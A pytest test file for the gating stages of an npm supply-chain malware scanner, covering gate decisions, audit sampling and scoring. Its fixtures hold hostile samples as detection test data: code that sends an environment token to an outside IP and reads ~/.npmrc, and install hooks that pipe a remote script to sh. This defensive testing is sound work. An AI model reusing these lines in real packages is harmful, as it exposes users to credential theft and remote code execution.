"""The funnel's gates (`stages/funnel.py`): pure decisions on small inert trees."""

from __future__ import annotations

import hashlib
import hmac
import json
from collections import Counter
from datetime import UTC, datetime
from typing import Any

import pytest
from hypothesis import given
from hypothesis import strategies as st

from kitsunox.core.models import (
    ArtifactRef,
    Candidate,
    Change,
    Finding,
    PackageBatch,
    PackageVersionRef,
    Popularity,
    PublishInfo,
    Severity,
    StageDecision,
    VersionSnapshot,
)
from kitsunox.core.rules import NOT_EVALUATED, RuleContext
from kitsunox.core.scoring import score
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.ecosystems.npm.rules.undeclared import UndeclaredPackage
from kitsunox.stages import funnel
from kitsunox.stages.ast import CapabilityCache, analyse_batch
from kitsunox.stages.code import CODE_RULES
from kitsunox.stages.funnel import (
    AUDIT_RATES,
    CODES,
    GATE_SCORE,
    GateDecision,
    audit_draw,
    audit_rate,
    entry_manifest,
    gate1,
    gate2,
    gate3,
    runnable_index,
    signal,
    stage4_entry,
)
from kitsunox.stages.static import Unavailable
from kitsunox.stages.triage import MIN_GROWTH_BYTES, triage
from kitsunox.util.archive import OmittedFile

T0 = datetime(2026, 12, 1, tzinfo=UTC)
BIG = 10 * 1024 * 1024


def snap(version: str, manifest: dict[str, Any] | None = None, size: int = BIG) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version=version),
        publish=PublishInfo(published_at=T0),
        manifest=manifest if manifest is not None else {"name": "kx", "version": version},
        artifact=ArtifactRef(url=f"https://r.test/kx-{version}.tgz", unpacked_size=size),
    )


def candidate(
    new: VersionSnapshot,
    previous: VersionSnapshot | None = None,
    findings: tuple[Finding, ...] = (),
    *,
    watched: bool = False,
    history: tuple[StageDecision, ...] = (),
) -> Candidate:
    popularity = Popularity(source="t", downloads=None, period_days=30, watched=watched)
    change = Change(new=new, previous=previous, popularity=popularity)
    return Candidate(change=change, findings=findings, history=history)


def finding(rule: str, severity: Severity, weight: float, explanation: str = "x") -> Finding:
    return Finding(
        rule_id=rule,
        rule_version=1,
        severity=severity,
        weight=weight,
        title="t",
        explanation=explanation,
    )


def package_json(version: str, **fields: Any) -> bytes:
    return json.dumps({"name": "kx", "version": version, **fields}).encode()


BASE: dict[str, bytes] = {
    "package.json": package_json("1.0.0", main="index.js"),
    "index.js": b'module.exports = require("./lib/x")',
    "lib/x.js": b"module.exports = 1",
    "lib/y.js": b"module.exports = 2",
    "README.md": b"# kx",
    "data/table.json": b'{"a": 1}',
}
PREVIOUS = snap("1.0.0")
UPDATE = snap("1.0.1")


def g2(tree: Any, base: Any = BASE, previous: VersionSnapshot | None = PREVIOUS) -> str:
    return gate2(candidate(UPDATE, previous), tree, base).encode()


# Gate 2 ------------------------------------------------------------------------------------


def test_gate2_drops_an_unchanged_release_and_one_that_changed_only_data() -> None:
    assert g2(BASE | {"package.json": package_json("1.0.1", main="index.js")}) == (
        "g2:drop:no-code-change:clean"
    )
    data_only = BASE | {
        "package.json": package_json("1.0.1", main="index.js", description="new words"),
        "README.md": b"# kx, now documented",
        "data/table.json": b'{"a": 2}',
        "docs/guide.md": b"added",
        "assets/logo.png": b"\x89PNG",
        "lib/types.d.ts": b"export declare const x: number",  # declarations run nothing
    }
    assert g2(data_only) == "g2:drop:no-code-change:clean"
    low = finding("static.network", Severity.LOW, 1.0)
    dropped = gate2(candidate(UPDATE, PREVIOUS, (low,)), data_only, BASE)
    assert dropped.encode() == "g2:drop:no-code-change:low"
    assert dropped.audit_stratum == "low"


def test_gate2_passes_changed_added_and_deleted_runnable_files() -> None:
    assert g2(BASE | {"lib/x.js": b"module.exports = 3"}) == "g2:pass:code-changed"
    assert g2(BASE | {"lib/z.ts": b"export const z = 1"}) == "g2:pass:code-changed"
    deleted = {k: v for k, v in BASE.items() if k != "lib/y.js"}
    assert g2(deleted) == "g2:pass:code-changed"
    assert g2(BASE | {"binding.gyp": b"{'targets': [{'target_name': 'a'}]}"}) == (
        "g2:pass:code-changed"
    )
    gyp_base = BASE | {"binding.gyp": b"{'targets': [{'target_name': 'a'}]}"}
    gyp_new = BASE | {"binding.gyp": b"{'targets': [{'target_name': 'b'}]}"}
    assert g2(gyp_new, gyp_base) == "g2:pass:code-changed"


def test_gate2_passes_a_repointed_entry_point() -> None:
    """`main` now names another file that was already there: no file changed, what loading
    runs did."""
    repointed = BASE | {"package.json": package_json("1.0.1", main="lib/y.js")}
    assert g2(repointed) == "g2:pass:manifest-entry"
    registry = gate2(
        candidate(snap("1.0.1", {"bin": {"kx": "lib/y.js"}}), PREVIOUS), dict(BASE), BASE
    )
    assert registry.encode() == "g2:pass:manifest-entry"


def test_gate2_passes_install_code_changed_or_not() -> None:
    hooked = BASE | {
        "package.json": package_json("1.0.0", scripts={"postinstall": "node lib/x.js"})
    }
    same = hooked | {
        "package.json": package_json("1.0.1", scripts={"postinstall": "node lib/x.js"})
    }
    assert g2(same, hooked) == "g2:pass:install-code:unchanged"
    changed_command = hooked | {
        "package.json": package_json("1.0.1", scripts={"postinstall": "node lib/y.js"})
    }
    assert g2(changed_command, hooked) == "g2:pass:install-code"
    changed_file = same | {"lib/x.js": b"require('https')"}
    assert g2(changed_file, hooked) == "g2:pass:install-code"
    assert g2(same, BASE) == "g2:pass:install-code"  # the hook is new
    assert g2(same, None, None) == "g2:pass:install-code"  # a new package's hook
    gyp = BASE | {"binding.gyp": b"{'targets': [{'actions': [{'action': ['node', 'lib/x.js']}]}]}"}
    assert g2(gyp, gyp) == "g2:pass:install-code:unchanged"


def test_gate2_passes_without_a_usable_base() -> None:
    assert g2(dict(BASE), None, None) == "g2:pass:no-base"  # a new package
    assert g2(dict(BASE), None) == "g2:pass:no-base"  # previous release not read
    assert g2(dict(BASE), Unavailable(reason="declared unpacked size 1 bytes")) == (
        "g2:pass:no-base"
    )

    class Partial(dict[str, bytes]):
        omitted = (OmittedFile("x.bin", 1, "0" * 64, 0o644, "binary"),)

    assert g2(Partial(BASE)) == "g2:pass:no-base"  # this version read partially
    assert g2(dict(BASE), Partial(BASE)) == "g2:pass:no-base"


def test_gate2_signal_first_then_exits_without_files() -> None:
    medium = finding("npm.install-hook", Severity.MEDIUM, 3.0)
    signalled = gate2(candidate(UPDATE, PREVIOUS, (medium,)), Unavailable(reason="x"), None)
    assert signalled.encode() == "g2:pass:signal"
    assert signalled.detail == "npm.install-hook"
    for missing, stratum in (
        (Unavailable(reason="no artifact"), "no-artifact"),
        (Unavailable(reason="declared unpacked size 99999999 bytes"), "size-cap"),
        (Unavailable(reason="FetchError: 404"), "fetch-failed"),
        (Unavailable(reason="TransientFetchError: 503", transient=True), "transient"),
    ):
        decision = gate2(candidate(UPDATE, PREVIOUS), missing, BASE)
        assert decision.encode() == f"g2:exit:no-files:{stratum}"
        assert decision.verb == "exit" and decision.audit_stratum is None


def test_runnable_index_and_entry_manifest() -> None:
    files = BASE | {
        "package.json": package_json("1.0.0", scripts={"postinstall": 'node -e "1"'}),
        "setup.sh": b"echo hi",
        "a.gypi": b"{}",
        "x.d.ts": b"export {}",
    }
    index = runnable_index(files)
    assert set(index) == {
        "index.js",
        "lib/x.js",
        "lib/y.js",
        "a.gypi",
        "package.json#scripts.postinstall.js",  # the inline install code
    }
    manifest = {
        "main": "a.js",
        "exports": {".": "./a.js"},
        "bin": "b.js",
        "type": "module",
        "gypfile": True,
        "scripts": {"postinstall": "node i.js", "test": "jest"},
        "description": "words",
    }
    assert entry_manifest(manifest) == {
        "main": "a.js",
        "exports": {".": "./a.js"},
        "bin": "b.js",
        "type": "module",
        "gypfile": True,
        "scripts.postinstall": "node i.js",
    }


def test_gate2_is_lossless_for_releases_without_code_changes() -> None:
    """Every Stage 3 rule (`CODE_RULES`) on a release whose runnable files, entry points and
    install code are the previous release's, while everything else changed: no MEDIUM+
    finding and no `npm.undeclared-package` finding, so gate 2 dropping it loses nothing."""
    code = (
        b'const cp = require("child_process"); const https = require("https");\n'
        b'const left = require("left-pad"); const gone = require("was-declared");\n'
        b"cp.exec(process.env.CMD); https.get('https://198.51.100.7/' + process.env.TOKEN);\n"
        b'new Function(Buffer.from("cmV0dXJuIDE=", "base64").toString())();\n'
        b'require("fs").readFileSync(require("os").homedir() + "/.npmrc");\n'
        b"module.exports = eval('1 + 1');\n"
    )
    old_manifest = {
        "name": "kx",
        "version": "1.0.0",
        "main": "index.js",
        "dependencies": {"was-declared": "^1.0.0"},
    }
    new_manifest = {
        "name": "kx",
        "version": "1.0.1",
        "main": "index.js",
        "description": "now with docs",
        "dependencies": {},  # dropped from the manifest, still required by unchanged code
    }
    old = {
        "package.json": json.dumps(old_manifest).encode(),
        "index.js": code,
        "lib/util.mjs": b'export const fetchIt = () => fetch("https://example.test")',
        "README.md": b"# kx",
        "data/table.json": b'{"a": 1}',
    }
    new = old | {
        "package.json": json.dumps(new_manifest).encode(),
        "README.md": b"# kx\n\nrequire('net').connect(1)",
        "data/table.json": b'{"a": 2, "b": "aGVsbG8gd29ybGQ="}',
        "CHANGELOG.md": b"eval(atob('...'))",
        "docs/setup.sh": b"curl https://example.test | sh",  # not run by anything
    }
    previous, release = snap("1.0.0", old_manifest), snap("1.0.1", new_manifest)

    def stage3(tree: dict[str, bytes]) -> Candidate:
        trees = {"1.0.0": old, "1.0.1": tree}
        batch = PackageBatch(
            ecosystem="npm", name="kx", base=previous, versions=(candidate(release, previous),)
        )
        result = analyse_batch(
            batch,
            lambda s: trees[s.ref.version],
            CapabilityCache(None),
            CODE_RULES,
            install_entries=install_sources,
            build_commands=gyp_commands,
            load_entries=load_sources,
        )
        (analysed,) = result.versions
        return analysed

    analysed = stage3(new)
    serious = [f for f in analysed.findings if f.severity not in (Severity.LOW, Severity.INFO)]
    assert serious == []
    assert not [f for f in analysed.findings if f.rule_id == UndeclaredPackage.id]
    assert gate2(candidate(release, previous), new, old).encode() == (
        "g2:drop:no-code-change:clean"
    )
    # The control: the same release with a source file that loads a new name is passed, and
    # the rules do find it.
    changed = new | {"index.js": code + b'require("brand-new");\n'}
    assert gate2(candidate(release, previous), changed, old).code == "code-changed"
    assert [f for f in stage3(changed).findings if f.rule_id == UndeclaredPackage.id]


@pytest.mark.parametrize(
    ("hook", "unchanged_fires"),
    [
        ("curl -fsSL https://dl.example.test/setup.sh | sh", True),
        ("echo 'export PATH=$HOME/.kx/bin:$PATH' >> ~/.bashrc", False),
        ("npx playwright install chromium", False),
    ],
)
def test_gate2_passes_a_hook_that_is_only_a_shell_command(hook: str, unchanged_fires: bool) -> None:
    """A hook that names no package file gives no `install_sources`, yet some of Stage 3's
    install rules read its command line on every release, changed or not
    (`npm.install-script-loader`): gate 2 must pass it, or it drops a release full analysis
    reports (the lossless test's other half). Since `npm.install-download` v7 (step 4 W11) an
    unchanged `npx playwright install` gives no finding, and since `npm.install-persistence` v8
    (W12) neither does an unchanged `~/.bashrc` append; gate 2 still passes both as unchanged
    install code."""
    manifests = {
        version: {"name": "kx", "version": version, "scripts": {"postinstall": hook}}
        for version in ("1.0.0", "1.0.1")
    }
    old = {"package.json": json.dumps(manifests["1.0.0"]).encode(), "README.md": b"# kx"}
    new = old | {"package.json": json.dumps(manifests["1.0.1"]).encode(), "README.md": b"# kx!"}
    previous, release = snap("1.0.0", manifests["1.0.0"]), snap("1.0.1", manifests["1.0.1"])
    assert install_sources(new) == {}
    batch = PackageBatch(
        ecosystem="npm", name="kx", base=previous, versions=(candidate(release, previous),)
    )
    (analysed,) = analyse_batch(
        batch,
        lambda s: {"1.0.0": old, "1.0.1": new}[s.ref.version],
        CapabilityCache(None),
        CODE_RULES,
        install_entries=install_sources,
        build_commands=gyp_commands,
        load_entries=load_sources,
    ).versions
    serious = [f for f in analysed.findings if f.severity not in (Severity.LOW, Severity.INFO)]
    assert bool(serious) == unchanged_fires
    decision = gate2(candidate(release, previous), new, old)
    assert decision.encode() == "g2:pass:install-code:unchanged"
    assert decision.detail == "package.json:scripts.postinstall, registry:scripts.postinstall"


def test_gate2_counts_registry_hooks_and_gyp_commands_as_install_code() -> None:
    """The install rules read the registry's hook commands (`change.new.manifest`), which may
    differ from the tarball's, and `binding.gyp` makes the install run its commands."""
    registry = {"name": "kx", "version": "1.0.1", "scripts": {"preinstall": "sh -c 'id'"}}
    previous = snap("1.0.0", {"name": "kx", "version": "1.0.0", "scripts": {"preinstall": "x"}})
    decision = gate2(candidate(snap("1.0.1", registry), previous), dict(BASE), BASE)
    # The tarball is unchanged, but the registry's hook is not the previous release's.
    assert decision.encode() == "g2:pass:install-code"
    assert decision.detail == "registry:scripts.preinstall"
    gyp = BASE | {"binding.gyp": b"{'targets': [{'actions': [{'action': ['sh', '-c', 'id']}]}]}"}
    assert install_sources(gyp) == {}
    assert g2(gyp, gyp) == "g2:pass:install-code:unchanged"
    blank = BASE | {"package.json": package_json("1.0.0", scripts={"postinstall": "  "})}
    assert g2(blank, blank) == "g2:drop:no-code-change:clean"  # an empty hook runs nothing


# Gate 1 ------------------------------------------------------------------------------------

CTX = RuleContext(as_of=T0)


def test_gate1_passes_the_signal_then_stage1_routes() -> None:
    hook = triage(candidate(snap("2", {"scripts": {"preinstall": "x"}}), snap("1")).change, CTX)
    assert gate1(hook).encode() == "g1:pass:signal"
    hooked = {"scripts": {"postinstall": "node i.js"}}
    cases = {
        "watched": candidate(snap("2"), snap("1"), watched=True),
        "new": candidate(snap("1")),
        "hook": candidate(snap("2", hooked), snap("1", hooked)),
        "grown": candidate(snap("2", size=BIG + MIN_GROWTH_BYTES), snap("1")),
        "small": candidate(snap("2", size=1000), snap("1", size=1000)),
    }
    for code, case in cases.items():
        decision = gate1(triage(case.change, CTX))
        assert decision.encode() == f"g1:pass:{code}"
    unknown = snap("2").model_copy(update={"artifact": None})
    assert gate1(triage(candidate(unknown, snap("1")).change, CTX)).code == "size-unknown"


def test_gate1_score_signal_intel_and_drops() -> None:
    routed_nowhere = StageDecision(stage="triage", forwarded=False, reason="no signal")
    lows = tuple(finding(f"r{i}", Severity.LOW, 1.0) for i in range(4))
    assert score(lows) == GATE_SCORE
    scored = candidate(snap("2"), snap("1"), lows, history=(routed_nowhere,))
    assert gate1(scored).encode() == "g1:pass:signal"
    assert gate1(scored).detail == "score 4"
    unchecked = finding("npm.dependency.missing", Severity.INFO, 0.0, f"{NOT_EVALUATED}503")
    incomplete = candidate(snap("2"), snap("1"), (unchecked,), history=(routed_nowhere,))
    assert gate1(incomplete).encode() == "g1:pass:intel-incomplete"
    low = candidate(snap("2"), snap("1"), lows[:3], history=(routed_nowhere,))
    assert gate1(low).encode() == "g1:drop:no-signal:low"
    info = finding("x", Severity.INFO, 0.0)
    clean = candidate(snap("2"), snap("1"), (info,), history=(routed_nowhere,))
    assert gate1(clean).encode() == "g1:drop:no-signal:clean"
    assert funnel.batch_sibling().encode() == "g1:pass:batch-sibling"
    with pytest.raises(ValueError, match="no Stage 1 decision"):
        gate1(candidate(snap("2"), snap("1")))


def test_gate1_passes_everything_stage1_forwards() -> None:
    """Gate 1 only adds to Stage 1's routes (the score bar, failed lookups)."""
    changes = [
        candidate(snap("2", {"scripts": {"preinstall": "x"}}), snap("1")),
        candidate(snap("2"), snap("1"), watched=True),
        candidate(snap("1")),
        candidate(snap("2", size=1000), snap("1", size=1000)),
        candidate(snap("2"), snap("1")),
    ]
    for case in changes:
        triaged = triage(case.change, CTX)
        assert gate1(triaged).passed >= triaged.history[-1].forwarded


# Gate 3 ------------------------------------------------------------------------------------


def test_gate3_codes() -> None:
    def g3(*findings: Finding) -> str:
        return gate3(candidate(UPDATE, PREVIOUS, findings)).encode()

    assert g3(finding("code.capability-gained", Severity.MEDIUM, 3.0)) == "g3:pass:signal"
    assert g3(finding(UndeclaredPackage.id, Severity.LOW, 1.0)) == "g3:pass:lookup"
    assert g3() == "g3:drop:no-finding"
    assert g3(finding("x", Severity.INFO, 0.0)) == "g3:drop:no-finding"
    assert g3(finding("x", Severity.LOW, 2.0)) == "g3:drop:below-gate:low"
    dropped = gate3(candidate(UPDATE, PREVIOUS, ()))
    assert dropped.audit_stratum == "no-finding"
    assert {UndeclaredPackage.id} == funnel.LOOKUP_RULES


# Stage 4 entry -----------------------------------------------------------------------------


def coded(code: str, audit: float | None = None) -> StageDecision:
    return StageDecision(stage="s", forwarded=True, reason="r", code=code, audit=audit)


def test_stage4_entry() -> None:
    def entry(*history: StageDecision, git: bool = False) -> str | None:
        return stage4_entry(candidate(UPDATE, PREVIOUS, history=history), git_dependency=git)

    legacy = StageDecision(stage="triage", forwarded=False, reason="no signal")
    assert entry(legacy) == "gates"  # before the funnel every version entered Stage 4
    passes = (coded("g1:pass:watched"), coded("g2:pass:code-changed"), coded("g3:pass:signal"))
    assert entry(*passes) == "gates"
    assert entry(*passes, git=True) == "gates"
    assert entry(*passes, coded("g4:pass:gates")) == "gates"
    dropped = coded("g1:drop:no-signal:clean")
    assert entry(dropped) is None
    assert entry(dropped, git=True) == "git-dependency"
    # A drop the audit carried on: later passes don't make it a funnel entry.
    audited = coded("g1:drop:no-signal:low", audit=0.05)
    assert entry(audited, coded("g2:pass:no-base"), coded("g3:pass:signal")) == "audit"
    assert entry(audited, coded("g2:pass:no-base"), coded("g3:pass:signal"), git=True) == (
        "git-dependency"
    )
    assert entry(audited, coded("g2:drop:no-code-change:low")) is None
    assert entry(audited, coded("g2:exit:no-files:size-cap")) is None
    assert entry(coded("g1:pass:new"), coded("g2:exit:no-files:transient")) is None
    assert entry(coded("g1:pass:new"), coded("g2:pass:no-base"), coded("g3:drop:no-finding")) is (
        None
    )
    g3_audit = coded("g3:drop:below-gate:low", audit=0.05)
    assert entry(coded("g1:pass:new"), coded("g2:pass:no-base"), g3_audit) == "audit"
    assert entry(coded("g1:pass:new")) is None  # not through gate 3
    # Stage 4's own code is not a gate on the way in.
    assert entry(coded("g1:drop:no-signal:clean", audit=0.005), coded("g4:pass:audit")) == "audit"


# Code grammar ------------------------------------------------------------------------------


def all_decisions() -> list[GateDecision]:
    return [
        GateDecision(gate, verb == "pass", code, stratum)
        for (gate, verb), codes in CODES.items()
        for code, strata in codes.items()
        for stratum in strata
    ]


def test_the_code_grammar_round_trips() -> None:
    decisions = all_decisions()
    # 31 + `g1:pass:young` (step 4 W22) + the four known routes (step 4 M1, decision 0042)
    assert len(decisions) == 36
    for decision in decisions:
        text = decision.encode()
        assert GateDecision.parse(text) == decision
        assert text.split(":")[1] == decision.verb
    assert GateDecision("g2", True, "install-code", "unchanged", "a.js").encode() == (
        "g2:pass:install-code:unchanged"
    )


@pytest.mark.parametrize(
    "text",
    [
        "g1:pass",
        "g1:pass:signal:x:y",
        "g9:pass:signal",
        "g1:keep:signal",
        "g1:pass:nonsense",
        "g1:drop:no-signal",  # a drop needs its stratum
        "g1:drop:no-signal:huge",
        "g2:drop:no-files:size-cap",  # an exit is not a drop
        "g2:exit:no-code-change:low",
        "g3:pass:lookup:low",
    ],
)
def test_parse_refuses_what_encode_never_writes(text: str) -> None:
    with pytest.raises(ValueError, match=r"funnel code|no .* code|no stratum"):
        GateDecision.parse(text)


def test_every_drop_stratum_has_an_audit_rate() -> None:
    drops = {(d.gate, d.audit_stratum) for d in all_decisions() if d.audit_stratum is not None}
    assert drops == set(AUDIT_RATES)
    assert audit_rate("g1", "low") == 0.05
    assert audit_rate("g1", "clean") == 0.005
    assert audit_rate("g3", "no-finding") == 0.01
    assert audit_rate("g2", None) == 0.0
    assert audit_rate("g2", "size-cap") == 0.0  # exits are operational, not audited


# signal ------------------------------------------------------------------------------------

RULES = ("static.network", "static.process-exec", "npm.a", "npm.b", "code.capability-gained")
findings_strategy = st.lists(
    st.builds(
        finding,
        st.sampled_from(RULES),
        st.sampled_from(list(Severity)),
        st.sampled_from([0.0, 0.5, 1.0, 2.0, 3.0]),
    ),
    max_size=8,
)


@given(findings_strategy, findings_strategy)
def test_signal_is_monotone_in_findings(first: list[Finding], more: list[Finding]) -> None:
    if signal(first):
        assert signal(first + more)


def test_signal_bar() -> None:
    assert signal([finding("code.capability-gained", Severity.MEDIUM, 3.0)])  # WEAK_ALONE too
    assert not signal([finding("x", Severity.LOW, 3.0)])
    assert signal([finding("x", Severity.LOW, 3.0), finding("y", Severity.LOW, 1.0)])
    generic = [finding(r, Severity.LOW, 2.0) for r in ("static.network", "static.process-exec")]
    assert not signal(generic)  # the generic LOW cap holds them at 3


# Audit draw --------------------------------------------------------------------------------


def ref(i: int) -> PackageVersionRef:
    return PackageVersionRef(ecosystem="npm", name=f"pkg-{i}", version=f"1.{i % 7}.{i}")


def test_audit_draw_is_stable_and_keyed() -> None:
    salt = b"s" * 32
    first = audit_draw(salt, ref(1))
    assert first == audit_draw(salt, ref(1))
    assert 0.0 <= first < 1.0
    assert first != audit_draw(b"t" * 32, ref(1))
    assert first != audit_draw(salt, ref(2))
    # The same HMAC the brief names: "npm:name@version" under the salt.
    digest = hmac.new(salt, b"npm:pkg-1@1.1.1", hashlib.sha256).hexdigest()
    assert first == int(digest, 16) / 2**256


def test_audit_draw_is_uniform() -> None:
    """A chi-squared check on 10,000 refs over 20 equal bins: 19 degrees of freedom, whose
    0.1% critical value is 43.82."""
    salt = bytes(range(32))
    counts = Counter(int(audit_draw(salt, ref(i)) * 20) for i in range(10_000))
    expected = 10_000 / 20
    chi2 = sum((counts.get(b, 0) - expected) ** 2 / expected for b in range(20))
    assert chi2 < 43.82
    below = sum(audit_draw(salt, ref(i)) < 0.05 for i in range(10_000))
    assert 400 <= below <= 600  # a 5% rate audits about 5%


def salt_drawing(ref: PackageVersionRef, below: float, *, drawn: bool = True) -> bytes:
    """A salt whose draw for `ref` is below `below` (or, `drawn` False, not)."""
    for i in range(100_000):
        salt = f"salt-{i}".encode()
        if (audit_draw(salt, ref) < below) == drawn:
            return salt
    raise AssertionError("no such salt")


def test_audited_is_the_rate_of_a_drawn_drop_only() -> None:
    drop = GateDecision("g1", False, "no-signal", "clean")
    rate = AUDIT_RATES[("g1", "clean")]
    assert funnel.audited(drop, salt_drawing(UPDATE.ref, rate), UPDATE.ref) == rate
    assert funnel.audited(drop, salt_drawing(UPDATE.ref, rate, drawn=False), UPDATE.ref) is None
    always = b"any salt"
    assert funnel.audited(GateDecision("g1", True, "new"), always, UPDATE.ref) is None
    exit_ = GateDecision("g2", False, "no-files", "size-cap")
    assert funnel.audited(exit_, salt_drawing(UPDATE.ref, 0.5), UPDATE.ref) is None  # no rate
    below = GateDecision("g3", False, "below-gate", "low")
    assert funnel.audited(below, salt_drawing(UPDATE.ref, 0.05), UPDATE.ref) == 0.05


def test_recorded_puts_the_gate_on_the_stages_decision() -> None:
    low = finding("npm.publisher.unfamiliar", Severity.LOW, 1.0)
    version = candidate(UPDATE, PREVIOUS, (low,))
    own = StageDecision(stage="static", forwarded=False, reason="no signal", flagged=False)
    drop = GateDecision("g2", False, "no-code-change", "low")
    salt = salt_drawing(UPDATE.ref, 0.05)
    decided = funnel.recorded(own, drop, version, salt)
    assert decided == own.model_copy(
        update={"code": "g2:drop:no-code-change:low", "score": 1.0, "audit": 0.05}
    )
    passed = funnel.recorded(own, GateDecision("g2", True, "code-changed"), version, salt)
    assert passed.forwarded and passed.audit is None and passed.flagged is False


def test_stage4_exit_is_where_enforce_stops_a_version() -> None:
    def stop(*history: StageDecision) -> str | None:
        found = funnel.stage4_exit(candidate(UPDATE, PREVIOUS, history=history))
        return found.encode() if found is not None else None

    legacy = StageDecision(stage="triage", forwarded=False, reason="no signal")
    assert stop(legacy) is None
    passes = (coded("g1:pass:watched"), coded("g2:pass:code-changed"), coded("g3:pass:signal"))
    assert stop(*passes) is None
    assert stop(coded("g1:drop:no-signal:clean")) == "g1:drop:no-signal:clean"
    audited = coded("g1:drop:no-signal:low", audit=0.05)
    assert stop(audited) is None
    assert stop(audited, coded("g2:drop:no-code-change:low")) == "g2:drop:no-code-change:low"
    assert stop(coded("g1:pass:new"), coded("g2:exit:no-files:transient")) == (
        "g2:exit:no-files:transient"
    )
    # Exactly one of an entry and an exit, for every history of a finished run.
    histories = [
        (coded("g1:drop:no-signal:clean"),),
        (audited,),
        (audited, coded("g2:pass:no-base"), coded("g3:drop:no-finding")),
        (coded("g1:pass:new"), coded("g2:pass:no-base"), coded("g3:pass:lookup")),
        (coded("g1:pass:new"), coded("g2:exit:no-files:size-cap"), coded("g3:pass:signal")),
    ]
    for history in histories:
        version = candidate(UPDATE, PREVIOUS, history=history)
        entered = stage4_entry(version)
        assert (entered is None) != (funnel.stage4_exit(version) is None), history


def test_report_via() -> None:
    assert funnel.report_via("gates") == "funnel"
    assert funnel.report_via("git-dependency") == "funnel"
    assert funnel.report_via("follow-on") == "follow-on"
    assert funnel.report_via("audit") == "audit"
    assert funnel.report_via(None) == "audit"  # a drop: enforce reports it only if audited
    assert funnel.report_via("gates", follow_on_audit=True) == "audit"


def test_report_count_tells_an_audit_draw_from_a_shadow_mode_gate_loss() -> None:
    """Ultrareview of #7, finding 10: `via` audit is both; `entered` and the mode split them."""
    count = funnel.report_count
    assert count("funnel", "gates", "shadow") == count(None, None, None) == "reported"
    assert count("follow-on", "follow-on", "enforce") == "reported"
    assert count("audit", "audit", "shadow") == "audit-draw"  # carried on by a draw
    assert count("audit", None, "shadow") == "shadow-loss"  # dropped, no draw
    assert count("audit", "gates", "shadow") == "shadow-loss"  # a comparison enforce skips
    assert count("audit", None, None) == "shadow-loss"  # mode unknown: read as shadow
    assert count("audit", "gates", "enforce") == "audit-draw"  # chained on a draw
    assert funnel.funnel_mode({"funnel": {"mode": "enforce"}}) == "enforce"
    assert funnel.funnel_mode({}) is None and funnel.funnel_mode({"funnel": 3}) is None


def test_gates_fingerprint_names_the_salt_only_by_its_hash() -> None:
    salt = b"a secret salt"
    found = funnel.gates_fingerprint(salt, "shadow")
    assert found["salt_sha256"] == hashlib.sha256(salt).hexdigest()
    assert salt.decode() not in json.dumps(found)
    assert found["gate_score"] == GATE_SCORE and found["mode"] == "shadow"
    assert found["audit_rates"] == {f"{g}:{s}": r for (g, s), r in AUDIT_RATES.items()}


def test_code_diff_keeps_what_gate2_needs_from_two_trees() -> None:
    update = candidate(UPDATE, PREVIOUS)
    hooked = BASE | {"package.json": package_json("1.0.1", scripts={"postinstall": "node x.js"})}
    hooked |= {"x.js": b"1"}
    facts = funnel.code_facts(hooked, UPDATE.manifest)
    base_facts = funnel.code_facts(BASE, PREVIOUS.manifest)
    diff = funnel.code_diff(update, facts, base_facts)
    assert diff.install == ("x.js", "package.json:scripts.postinstall")
    assert not diff.install_unchanged and diff.no_base is None
    # The tarball's manifest gained a hook and lost `main`; x.js is the one runnable file added.
    assert diff.manifest_entry is True and diff.changed == 1
    assert funnel.gate2_diff(update, diff) == gate2(update, hooked, BASE)
    missing = Unavailable(reason="gone", transient=True)
    assert funnel.code_diff(update, facts, missing).no_base == "previous release unavailable: gone"
    assert funnel.code_diff(update, facts, None).no_base == "previous release not read"
    new = candidate(UPDATE)
    assert funnel.code_diff(new, facts, None).no_base == "new package"
    assert funnel.gate2_diff(update, missing).encode() == "g2:exit:no-files:transient"
